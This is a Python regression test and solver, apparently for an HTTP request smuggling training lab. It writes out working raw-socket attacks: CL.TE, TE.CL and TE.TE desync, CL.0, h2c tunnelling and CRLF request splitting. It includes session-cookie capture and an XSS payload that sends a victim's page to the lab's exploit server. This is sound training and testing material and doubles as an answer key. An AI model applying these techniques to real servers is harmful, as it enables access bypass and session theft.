#!/usr/bin/env python3
"""Solves every challenge of the HTTP request smuggling lab the intended way, over sockets only.

    python3 labs/request-smuggling/tests/solve.py                 # all eleven
    python3 labs/request-smuggling/tests/solve.py capture split   # only these

Poste Restante is a post office's website: a counter in front of departments. Smuggling means
writing a request whose end the counter and a department place differently, so that what is
left over is read as the start of the next request on the line they share. Every request here
is written out byte by byte and sent down a plain socket, because an HTTP library would tidy up
exactly the things that matter. It is the lab's regression test and, read top to bottom, a
compact walkthrough. Spoilers.
"""
import html
import os
import re
import socket
import sys
import time
import urllib.parse

sys.path.insert(0, os.path.join(os.path.dirname(os.path.abspath(__file__)), "..", "..", "..", "tests"))
from labkit import Client, FLAG_RE  # noqa: E402

LAB = "request-smuggling"
COUNTER = os.environ.get("REQUEST_SMUGGLING_APP_URL", "http://127.0.0.1:8540")
EXPLOIT = os.environ.get("REQUEST_SMUGGLING_EXPLOIT_URL", "http://localhost:8541")
NEW = os.environ.get("REQUEST_SMUGGLING_NEW_URL", "http://127.0.0.1:8542")
URLS = [COUNTER, EXPLOIT, NEW]

JSON = {"Accept": "application/json"}
FORM = "Content-Type: application/x-www-form-urlencoded"
server = Client(EXPLOIT)


def need(condition, message):
    if not condition:
        raise AssertionError(message)


def one_flag(text, what):
    found = set(FLAG_RE.findall(text))
    need(len(found) == 1, "%s: expected one flag, found %d in %r" % (what, len(found), text[-300:]))
    return found.pop()


# ---- raw HTTP ---------------------------------------------------------------------------------

def where(base):
    host, _, port = base.split("//", 1)[1].rstrip("/").partition(":")
    return host, int(port or 80)


class Answer:
    def __init__(self, raw_head, body):
        self.head = raw_head.decode("latin1")
        self.status = int(self.head.split(" ", 2)[1])
        self.body = body.decode("utf-8", "replace")


class Raw:
    """One connection, and exactly the bytes I write on it."""

    def __init__(self, base):
        self.sock = socket.create_connection(where(base), 10)
        self.buffer = b""

    def send(self, data):
        self.sock.sendall(data.encode("latin1") if isinstance(data, str) else data)

    def more(self):
        chunk = self.sock.recv(65536)
        self.buffer += chunk
        return bool(chunk)

    def answer(self, seconds=15):
        """The next answer on the connection, or None if none came in time."""
        self.sock.settimeout(seconds)
        try:
            while b"\r\n\r\n" not in self.buffer:
                if not self.more():
                    return None
            head, _, self.buffer = self.buffer.partition(b"\r\n\r\n")
            length = re.search(rb"(?im)^content-length:\s*(\d+)", head)
            while length is None or len(self.buffer) < int(length.group(1)):
                if not self.more():
                    break
            cut = int(length.group(1)) if length else len(self.buffer)
            body, self.buffer = self.buffer[:cut], self.buffer[cut:]
            return Answer(head, body)
        except socket.timeout:
            return None

    def close(self):
        try:
            self.sock.close()
        except OSError:
            pass


def one(base, request, seconds=15):
    """A request on a connection of its own, and its answer."""
    line = Raw(base)
    try:
        line.send(request)
        return line.answer(seconds)
    finally:
        line.close()


def get(path, *headers, base=COUNTER):
    return "".join(["GET %s HTTP/1.1\r\n" % path, "Host: %s:%d\r\n" % where(base)] + [h + "\r\n" for h in headers]) + "\r\n"


def clte(path, smuggled, base=COUNTER):
    """Content-Length covers everything. A reader of chunks stops at the empty chunk and leaves
    `smuggled` on the line."""
    body = "0\r\n\r\n" + smuggled
    return "POST %s HTTP/1.1\r\nHost: %s:%d\r\n%s\r\nContent-Length: %d\r\nTransfer-Encoding: chunked\r\n\r\n%s" % (
        (path,) + where(base) + (FORM, len(body), body))


def tecl(path, smuggled, coding="Transfer-Encoding: chunked", base=COUNTER):
    """One chunk holds `smuggled`. Content-Length covers only the line with the chunk's size, so a
    reader of lengths stops there and leaves the chunk on the line."""
    size = "%x" % len(smuggled)
    return "POST %s HTTP/1.1\r\nHost: %s:%d\r\n%s\r\nContent-Length: %d\r\n%s\r\n\r\n%s\r\n%s\r\n0\r\n\r\n" % (
        (path,) + where(base) + (FORM, len(size) + 2, coding, size, smuggled))


def waiting(first, body="x=1", *headers):
    """A smuggled request that says it is five bytes longer than what follows it in the chunk, so
    the department waits, and takes them from the next customer's request."""
    lines = [first] + list(headers) + [FORM, "Content-Length: %d" % (len(body) + len("\r\n0\r\n\r\n") + 5)]
    return "\r\n".join(lines) + "\r\n\r\n" + body


def after(attack, follow, base=COUNTER):
    """Sends the attack, then an ordinary request on another connection, and returns its answer."""
    first = one(base, attack)
    need(first is not None and first.status == 200, "the attack itself should be answered normally, got %s" % (first and first.status))
    answer = one(base, follow)
    need(answer is not None, "no answer to the request that followed")
    return answer


# ---- the attacker's server ----------------------------------------------------------------------

def call_in(victim, seconds=40):
    """Asks one of the lab's customers to call in and waits until they have left. The panel wants a
    stored page to send, though these two only ever open their own."""
    need(server.post("/_/save", {"path": "/blank", "body": "<!doctype html><title>Nothing</title>"}, headers=JSON).json().get("ok"), "could not store a page")
    sent = server.post("/_/deliver", {"victim": victim, "path": "/blank"}, headers=JSON).json()
    need(sent.get("ok"), "could not ask %s to call in: %r" % (victim, sent))
    end = time.monotonic() + seconds
    while time.monotonic() < end:
        row = [d for d in server.get("/_/state.json").json()["deliveries"] if d["job"] == sent["job"]]
        if row and row[0]["status"] not in ("queued", "visiting"):
            return row[0]["status"]
        time.sleep(0.4)
    raise AssertionError("%s never came back" % victim)


def arrives(prefix, seconds=40):
    end = time.monotonic() + seconds
    while time.monotonic() < end:
        for hit in server.get("/_/state.json").json()["hits"]:
            if hit["uri"].startswith(prefix):
                return hit.get("body") or ""
        time.sleep(0.4)
    raise AssertionError("nothing arrived at %s" % prefix)


# ---- easy ---------------------------------------------------------------------------------------

def tunnel():
    """The counter checks the first request of a connection to the telegraph room and then stands
    aside. The telegraph room says goodbye after every answer, so a browser hangs up. Nothing
    says the second request has to wait for the first answer."""
    refused = one(COUNTER, get("/telegrams/admin"))
    need(refused.status == 403, "the counter should refuse the back office, got %d" % refused.status)
    line = Raw(COUNTER)
    try:
        line.send(get("/telegrams/") + get("/telegrams/admin"))
        first = line.answer()
        need(first.status == 200 and "connection: close" in first.head.lower(), "the telegraph room should say goodbye after its answer")
        return one_flag(line.answer().body, "the telegraph room")
    finally:
        line.close()


def underscore():
    """The counter removes X-Remote-User from what customers send. The ledger is a WSGI program:
    it is handed HTTP_X_REMOTE_USER, and X_Remote_User becomes that too."""
    refused = one(COUNTER, get("/pensions/ledger", "X-Remote-User: postmaster"))
    need(refused.status == 403 and "<b>nobody</b>" in refused.body, "the counter should remove the header")
    return one_flag(one(COUNTER, get("/pensions/ledger", "X_Remote_User: postmaster")).body, "the ledger")


def clte_basic():
    """Letters: the counter goes by Content-Length, the department by chunks."""
    # the proof before the attack: a chunk that is cut short. The department waits for the rest,
    # and the counter gives up on it after six seconds.
    started = time.monotonic()
    probe = one(COUNTER, "POST /letters/ HTTP/1.1\r\nHost: x\r\nContent-Length: 4\r\nTransfer-Encoding: chunked\r\n\r\n1\r\nA\r\nX")
    need(probe.status == 504 and time.monotonic() - started > 4, "a short chunk should leave the letters department waiting")
    # the same probe at stamps is refused at once: that counter reads chunks itself
    need(one(COUNTER, "POST /stamps/ HTTP/1.1\r\nHost: x\r\nContent-Length: 4\r\nTransfer-Encoding: chunked\r\n\r\n1\r\nA\r\nX").status == 400,
         "the counter reads chunks for stamps and should refuse a size that is not one")
    confirm = after(clte("/letters/", "G"), get("/letters/"))
    need(confirm.status == 405 and "Unrecognized method GGET" in confirm.body, "a smuggled G should end up in front of the next request")
    return one_flag(after(clte("/letters/", "GET /letters/admin HTTP/1.1\r\nX-Ignore: X"), get("/letters/")).body, "the letters back office")


# ---- medium -------------------------------------------------------------------------------------

def tecl_basic():
    """Stamps: the counter goes by chunks, the department by Content-Length."""
    started = time.monotonic()
    probe = one(COUNTER, "POST /stamps/ HTTP/1.1\r\nHost: x\r\nContent-Length: 6\r\nTransfer-Encoding: chunked\r\n\r\n0\r\n\r\nX")
    need(probe.status == 504 and time.monotonic() - started > 4, "a length the chunks do not fill should leave the stamps department waiting")
    wrong = after(tecl("/stamps/", waiting("POST /stamps/admin HTTP/1.1")), get("/stamps/"))
    need(wrong.status == 401 and "localhost" in wrong.body, "without a Host of its own the smuggled request should be turned away")
    return one_flag(after(tecl("/stamps/", waiting("POST /stamps/admin HTTP/1.1", "x=1", "Host: localhost")), get("/stamps/")).body, "the stamps back office")


def tete():
    """Savings: both read chunks. Each can be talked out of it in a different way."""
    smuggled = waiting("POST /savings/admin HTTP/1.1")
    plain = after(tecl("/savings/", smuggled), get("/savings/"))
    need(plain.status == 200 and not FLAG_RE.search(plain.body), "with one clean header the two should agree")
    # two headers: the counter believes the first, the department the last
    twice = after(tecl("/savings/", smuggled, "Transfer-Encoding: chunked\r\nTransfer-encoding: cow"), get("/savings/"))
    flag = one_flag(twice.body, "the savings back office")
    # one header that only mentions chunks: enough for the counter, not a coding the department knows
    loose = after(tecl("/savings/", smuggled, "Transfer-Encoding: xchunked"), get("/savings/"))
    need(one_flag(loose.body, "the savings back office, second way") == flag, "a coding that only mentions chunked should work as well")
    # and the other way round: the counter reads a length, the department reads chunks
    turned = after(clte("/savings/", "GET /savings/admin HTTP/1.1\r\nX-Ignore: X").replace("Transfer-Encoding: chunked", "Transfer-Encoding: cow\r\nTransfer-Encoding: chunked"), get("/savings/"))
    need(one_flag(turned.body, "the savings back office, third way") == flag, "the last header saying chunked should work as well")
    return flag


def cl0():
    """The new counter is an nginx and reads everything properly. The archive behind it hands out
    files and never reads what a request carries: the body stays on the line nginx keeps open."""
    need(one(NEW, get("/archive/admin", base=NEW)).status == 403, "nginx should refuse the archive's back office")
    smuggled = "GET /archive/admin HTTP/1.1\r\nX-Ignore: X"
    attack = "POST /archive/circular-1987.txt HTTP/1.1\r\nHost: %s:%d\r\n%s\r\nContent-Length: %d\r\n\r\n%s" % (where(NEW) + (FORM, len(smuggled), smuggled))
    return one_flag(after(attack, get("/archive/", base=NEW), base=NEW).body, "the archive's back office")


def frame(kind, flags, stream, payload=b""):
    return len(payload).to_bytes(3, "big") + bytes([kind, flags]) + stream.to_bytes(4, "big") + payload


def h2c():
    """nginx passes Upgrade and Connection on to the queue display, which speaks HTTP/2 in clear.
    After the 101 nginx only moves bytes: the requests inside the tunnel never meet its rules."""
    need(one(NEW, get("/live/admin", base=NEW)).status == 403, "nginx should refuse the display's back office")
    line = Raw(NEW)
    try:
        line.send(get("/live/", "Connection: Upgrade, HTTP2-Settings", "Upgrade: h2c", "HTTP2-Settings: AAMAAABkAAQAoAAAAAIAAAAA", base=NEW))
        line.sock.settimeout(15)
        while b"\r\n\r\n" not in line.buffer:
            need(line.more(), "the connection closed before the switch")
        head, _, line.buffer = line.buffer.partition(b"\r\n\r\n")
        need(head.startswith(b"HTTP/1.1 101"), "expected 101 Switching Protocols, got %r" % head[:40])
        authority = ("%s:%d" % where(NEW)).encode()
        path = b"/live/admin"
        # HPACK by hand: :method GET and :scheme http from the static table, the other two spelled out
        block = b"\x82\x86\x04" + bytes([len(path)]) + path + b"\x01" + bytes([len(authority)]) + authority
        line.send(b"PRI * HTTP/2.0\r\n\r\nSM\r\n\r\n" + frame(4, 0, 0) + frame(1, 0x5, 3, block))
        page = b""
        while True:
            while len(line.buffer) < 9 or len(line.buffer) < 9 + int.from_bytes(line.buffer[:3], "big"):
                need(line.more(), "the tunnel closed before the page came")
            size, kind, flags = int.from_bytes(line.buffer[:3], "big"), line.buffer[3], line.buffer[4]
            stream = int.from_bytes(line.buffer[5:9], "big") & 0x7FFFFFFF
            payload, line.buffer = line.buffer[9:9 + size], line.buffer[9 + size:]
            if kind == 4 and not flags & 1:
                line.send(frame(4, 1, 0))                       # their settings: acknowledged
            if kind == 0 and stream == 3:
                page += payload
            if kind == 7 or (stream == 3 and kind in (0, 1) and flags & 1 and page):
                break
        return one_flag(page.decode("utf-8", "replace"), "the display's back office")
    finally:
        line.close()


# ---- hard ---------------------------------------------------------------------------------------

def rewrite():
    """Parcels is CL.TE like letters, but its back office wants the counter's stamp to say
    postmaster, and the stamp is a header whose name only the counter knows."""
    plain = after(clte("/parcels/", "GET /parcels/admin HTTP/1.1\r\nX-Ignore: X"), get("/parcels/"))
    need(plain.status == 401 and "says <b>customer</b>" in plain.body, "the smuggled request should inherit the next customer's stamp")
    # a search whose question is whatever comes next: the next request as the department got it
    search = "POST /parcels/search HTTP/1.1\r\n%s\r\nContent-Length: 500\r\n\r\nq=" % FORM
    # the request that follows is padded so there is plenty to swallow. What is not swallowed stays
    # on the line, so it ends in a blank line: the department reads it as a request, refuses it and hangs up.
    padding = "POST /parcels/ HTTP/1.1\r\nHost: %s:%d\r\n%s\r\nContent-Length: 704\r\n\r\n%s\r\n\r\n" % (where(COUNTER) + (FORM, "a" * 700))
    shown = html.unescape(after(clte("/parcels/", search), padding).body)
    stamp = re.search(r"^(X-[A-Za-z0-9-]+): customer\r?$", shown, re.M)
    need(stamp, "the counter's stamp did not show in %r" % shown[-400:])
    need(one(COUNTER, get("/parcels/")).status == 200, "the parcels counter should be back to normal")
    return one_flag(after(clte("/parcels/", "GET /parcels/admin HTTP/1.1\r\n%s: postmaster\r\nX-Ignore: X" % stamp.group(1)), get("/parcels/")).body,
                    "the parcels back office")


def capture():
    """A note for the board in the porch, with a length that reaches into the next customer's
    request. Agnes calls in, and her request, cookie included, is pinned up for everybody."""
    server.post("/_/clear", headers=JSON)
    session = None
    for size in range(380, 1500, 120):
        name = "s%d" % size
        note = "POST /letters/notes HTTP/1.1\r\n%s\r\nContent-Length: %d\r\n\r\nname=%s&text=" % (FORM, size + len("name=%s&text=" % name), name)
        need(one(COUNTER, clte("/letters/", note)).status == 200, "the attack itself should be answered normally")
        call_in("agnes")
        pinned = re.search(r'<pre>([^<]*)</pre><p class="by">%s</p>' % name, Client(COUNTER).get("/letters/").text)
        if pinned is None:
            break                                              # too long: the department waited for bytes that never came
        found = re.search(r"pr_letters=([0-9a-f]{32})", html.unescape(pinned.group(1)))
        if found:
            session = found.group(1)
            break
    need(session, "Agnes's cookie never showed on the board")
    return one_flag(one(COUNTER, get("/letters/box", "Cookie: pr_letters=" + session)).body, "Agnes's box")


def deliver():
    """The stamps page prints the visitor's User-Agent as it came. Nobody can make Bertrand's
    browser send a script there, but a smuggled request can be answered in place of his."""
    server.post("/_/clear", headers=JSON)
    script = "<script>fetch('/stamps/book').then(r=>r.text()).then(t=>navigator.sendBeacon('%s/book',t))</script>" % EXPLOIT
    need(script in one(COUNTER, get("/stamps/", "User-Agent: " + script)).body, "the stamps page should print the User-Agent as it came")
    need(one(COUNTER, tecl("/stamps/", waiting("GET /stamps/ HTTP/1.1", "x=1", "User-Agent: " + script))).status == 200, "the attack itself should be answered normally")
    call_in("bertrand")
    return one_flag(arrives("/book"), "Bertrand's stamp book")


# ---- final --------------------------------------------------------------------------------------

def split():
    """nginx passes customs the address as it decoded it. A line break in the address ends the
    request line early, and what follows is mine to write: a whole second request."""
    me = Client(NEW, follow=False)
    declared = me.post("/customs/declare", {"contents": "Tea, two tins"})
    number = declared.headers.get("Location", "").rsplit("/", 1)[-1]
    need(re.fullmatch(r"CH[0-9A-F]{8}", number), "no parcel number came back")
    need("Held" in me.get("/customs/parcel/" + number).text, "the parcel should be held")
    need("/customs/admin/release" in me.get("/archive/circular-2019.txt").text, "the circular should describe the officer's desk")
    need(me.post("/customs/admin/release", {"parcel": number}, headers={"X-Real-IP": "127.0.0.1"}).status == 403, "nginx should keep customers from the officer's desk")
    # the proof: an address that goes on after a line break still finds the parcel
    proof = one(NEW, get("/customs/parcel/%s%%20HTTP/1.1%%0d%%0aX-Ignore:%%20x" % number, base=NEW))
    need(proof.status == 200 and "Held" in proof.body, "customs should read the address up to the blank")
    body = "parcel=" + number
    written = ("/customs/none HTTP/1.1\r\nHost: customs\r\n\r\n"
               "POST /customs/admin/release HTTP/1.1\r\nHost: customs\r\nX-Real-IP: 127.0.0.1\r\n%s\r\nContent-Length: %d\r\n\r\n%s"
               "GET /customs/none" % (FORM, len(body), body))
    one(NEW, get(urllib.parse.quote(written, safe="/"), base=NEW))
    end = time.monotonic() + 10
    while time.monotonic() < end:
        page = me.get("/customs/parcel/" + number).text
        if "Released" in page:
            return one_flag(page, "the released parcel")
        time.sleep(0.3)
    raise AssertionError("the parcel was not released")


CHALLENGES = [
    ("tunnel", tunnel), ("underscore", underscore), ("clte", clte_basic),
    ("tecl", tecl_basic), ("tete", tete), ("cl0", cl0), ("h2c", h2c),
    ("rewrite", rewrite), ("capture", capture), ("deliver", deliver),
    ("split", split),
]


def isolation():
    """What must not work: every way in is a smuggled request, and each opens one door."""
    problems = []

    def check(condition, message):
        if not condition:
            problems.append(message)

    def quiet(answer):
        return answer is not None and not FLAG_RE.search(answer.head + answer.body)

    # nothing a customer can simply ask for holds a flag
    for path in ("/", "/about", "/letters/", "/stamps/", "/parcels/", "/savings/", "/telegrams/", "/pensions/", "/pensions/ledger",
                 "/letters/box", "/stamps/book", "/assets/site.css"):
        check(quiet(one(COUNTER, get(path))), "%s gives a flag away" % path)
    for path in ("/", "/customs/", "/archive/", "/archive/circular-2019.txt", "/live/", "/assets/site.css"):
        check(quiet(one(NEW, get(path, base=NEW))), "the new counter's %s gives a flag away" % path)

    # the back offices, asked for in every way a counter might read differently
    for department in ("letters", "stamps", "parcels", "savings", "telegrams"):
        for path in ("/%s/admin", "/%s/admin/", "/%s/admin?x=1", "/%s//admin", "/%s/./admin", "/%s/%%61dmin", "/%s/ADMIN", "//%s/admin", "/%s/x/../admin"):
            answer = one(COUNTER, get(path % department, "Host: localhost"))
            check(answer is not None and answer.status in (400, 403, 404) and quiet(answer), "%s opens at the old counter" % (path % department))
        answer = one(COUNTER, "GET http://localhost/%s/admin HTTP/1.1\r\nHost: localhost\r\n\r\n" % department)
        check(answer is not None and answer.status == 400, "an absolute address reaches %s" % department)
    for path in ("/archive/admin", "/archive/admin/", "/archive//admin", "/archive/%61dmin", "/archive/x/../admin", "/archive/ADMIN", "/archive/admin?x",
                 "/live/admin", "/live/%61dmin", "/live//admin", "/live/x/../admin", "/live/ADMIN"):
        answer = one(NEW, get(path, base=NEW))
        check(answer is not None and answer.status in (400, 403, 404) and quiet(answer), "%s opens at the new counter" % path)

    # headers only staff equipment sends, in the spellings the counter is supposed to know
    for header in ("X-Remote-User: postmaster", "x-remote-user: postmaster", "X-Remote-User : postmaster", " X-Remote-User: postmaster",
                   "X-Ignore: x\r\n X-Remote-User: postmaster", "X-REMOTE-USER:postmaster", "Remote-User: postmaster"):
        answer = one(COUNTER, get("/pensions/ledger", header))
        check(answer is not None and answer.status in (400, 403) and quiet(answer), "the ledger opens with %r" % header)
    # the ledger closes after every answer: nothing can be left on its line
    left = after(clte("/pensions/", "GET /pensions/ledger HTTP/1.1\r\nX_Remote_User: postmaster\r\nX-Ignore: X"), get("/pensions/"))
    check(left.status == 200 and quiet(left), "something stays on the line to pensions")

    # telegrams: the first request of a connection is the one the counter checks
    check(one(COUNTER, get("/telegrams/admin")).status == 403, "the telegraph room opens to a first request")
    both = Raw(COUNTER)
    try:
        both.send(get("/letters/") + get("/letters/admin"))
        first, second = both.answer(), both.answer()
        check(first is not None and second is not None and second.status == 403, "a second request on a connection reaches the letters back office")
    finally:
        both.close()

    # each pair of readers disagrees in one direction only
    for department, attack in (("letters", tecl("/letters/", waiting("POST /letters/admin HTTP/1.1"))),
                               ("stamps", clte("/stamps/", "GET /stamps/admin HTTP/1.1\r\nHost: localhost\r\nX-Ignore: X")),
                               ("savings", clte("/savings/", "GET /savings/admin HTTP/1.1\r\nX-Ignore: X")),
                               ("savings", tecl("/savings/", waiting("POST /savings/admin HTTP/1.1"))),
                               ("telegrams", clte("/telegrams/", "GET /telegrams/admin HTTP/1.1\r\nX-Ignore: X")),
                               ("telegrams", tecl("/telegrams/", waiting("POST /telegrams/admin HTTP/1.1")))):
        first = one(COUNTER, attack)
        follow = one(COUNTER, get("/%s/" % department))
        check(first is not None and quiet(first) and quiet(follow), "%s falls to the wrong kind of request" % department)
        one(COUNTER, get("/%s/" % department))

    # a header whose name is not written exactly is no header, for the counter and the departments alike
    for department in ("letters", "stamps", "savings", "parcels"):
        smuggled = "GET /%s/admin HTTP/1.1\r\nHost: localhost\r\nX-Ignore: X" % department
        for attack in ("POST /%s/ HTTP/1.1\r\nHost: x\r\nContent-Length : %d\r\n\r\n%s" % (department, len(smuggled), smuggled),
                       "POST /%s/ HTTP/1.1\r\nHost: x\r\n Content-Length: %d\r\n\r\n%s" % (department, len(smuggled), smuggled),
                       tecl("/%s/" % department, waiting("POST /%s/admin HTTP/1.1" % department, "x=1", "Host: localhost"), "Transfer-Encoding : chunked"),
                       tecl("/%s/" % department, waiting("POST /%s/admin HTTP/1.1" % department, "x=1", "Host: localhost"), "X-Ignore: x\r\n Transfer-Encoding: chunked"),
                       clte("/%s/" % department, smuggled).replace("Transfer-Encoding: chunked", "Transfer-Encoding : chunked")):
            first = one(COUNTER, attack, 8)
            follow = one(COUNTER, get("/%s/" % department))
            check((first is None or quiet(first)) and quiet(follow), "%s falls to a header with a blank in its name" % department)
            one(COUNTER, get("/%s/" % department))

    # the stamps back office wants a Host of its own, the parcels one a stamp nobody can guess
    wrong = after(tecl("/stamps/", waiting("POST /stamps/admin HTTP/1.1", "x=1", "Host: 127.0.0.1")), get("/stamps/", "Host: localhost"))
    check(wrong.status == 401 and quiet(wrong), "the stamps back office opens for another Host")
    for stamp in ("X-Hatch: postmaster", "X-Hatch-000000: postmaster", "X-Counter: postmaster", "X-Clerk-Token: postmaster", "X-Remote-User: postmaster"):
        wrong = after(clte("/parcels/", "GET /parcels/admin HTTP/1.1\r\n%s\r\nX-Ignore: X" % stamp), get("/parcels/"))
        check(wrong.status == 401 and quiet(wrong), "the parcels back office opens with %r" % stamp)

    # other people's things need their cookie, and the pages escape what is pinned up
    for path, cookie in (("/letters/box", "pr_letters"), ("/stamps/book", "pr_stamps")):
        for value in ("", "0" * 32, "' or '1'='1"):
            answer = one(COUNTER, get(path, "Cookie: %s=%s" % (cookie, value)))
            check(answer is not None and answer.status == 403 and quiet(answer), "%s opens with the cookie %r" % (path, value))
    Client(COUNTER).post("/letters/notes", {"name": "<i>n</i>", "text": "<script>alert(1)</script>"})
    board = Client(COUNTER).get("/letters/").text
    check("<script>alert(1)</script>" not in board and "<i>n</i>" not in board, "the board prints a note as markup")
    check("<b>x</b>" not in Client(COUNTER).post("/parcels/search", {"q": "<b>x</b>"}).text, "the parcels search prints markup")

    # the new counter: the body of a request to customs is read, and the desk is not reachable by address
    smuggled = "GET /customs/admin/release HTTP/1.1\r\nX-Ignore: X"
    one(NEW, "POST /customs/ HTTP/1.1\r\nHost: x\r\n%s\r\nContent-Length: %d\r\n\r\n%s" % (FORM, len(smuggled), smuggled))
    check(one(NEW, get("/customs/", base=NEW)).status == 200, "customs leaves a body on the line")
    me = Client(NEW, follow=False)
    number = me.post("/customs/declare", {"contents": "Soap"}).headers.get("Location", "").rsplit("/", 1)[-1]
    for path in ("/customs/admin/release", "/customs//admin/release", "/customs/%61dmin/release", "/customs/x/../admin/release", "/customs/admin%2frelease"):
        answer = one(NEW, "POST %s HTTP/1.1\r\nHost: x\r\nX-Real-IP: 127.0.0.1\r\n%s\r\nContent-Length: %d\r\n\r\nparcel=%s" % (path, FORM, 7 + len(number), number))
        check(answer is not None and answer.status in (400, 403, 404), "%s reaches the officer's desk" % path)
    # a second request written into the address, but from the wrong place
    body = "parcel=" + number
    for address in ("10.9.8.7", ""):
        written = ("/customs/none HTTP/1.1\r\nHost: customs\r\n\r\nPOST /customs/admin/release HTTP/1.1\r\nHost: customs\r\n%s%s\r\nContent-Length: %d\r\n\r\n%s"
                   "GET /customs/none" % ("X-Real-IP: %s\r\n" % address if address else "", FORM, len(body), body))
        one(NEW, get(urllib.parse.quote(written, safe="/"), base=NEW))
    time.sleep(0.5)
    check("Held" in me.get("/customs/parcel/" + number).text, "a parcel is released for somebody who is not at the desk")
    return problems


def solve_all(only=None):
    """Returns (challenge, flag, seconds, error) rows, plus one row per isolation problem."""
    results = []
    for slug, solver in CHALLENGES:
        if only and slug not in only:
            continue
        started = time.monotonic()
        try:
            flag = solver()
            error = None if flag and FLAG_RE.fullmatch(flag) else "no flag came back"
        except Exception as problem:  # noqa: BLE001
            flag, error = None, "%s: %s" % (type(problem).__name__, problem)
        results.append((slug, flag, time.monotonic() - started, error))
    if not only:
        try:
            problems = isolation()
        except Exception as problem:  # noqa: BLE001
            problems = ["%s: %s" % (type(problem).__name__, problem)]
        results += [("isolation", None, 0.0, problem) for problem in problems]
    return results


if __name__ == "__main__":
    failed = 0
    for slug, flag, seconds, error in solve_all(set(sys.argv[1:])):
        if error:
            failed += 1
        print("%-4s %-10s %5.1fs  %s" % ("FAIL" if error else "ok", slug, seconds, error or flag or ""))
    sys.exit(1 if failed else 0)
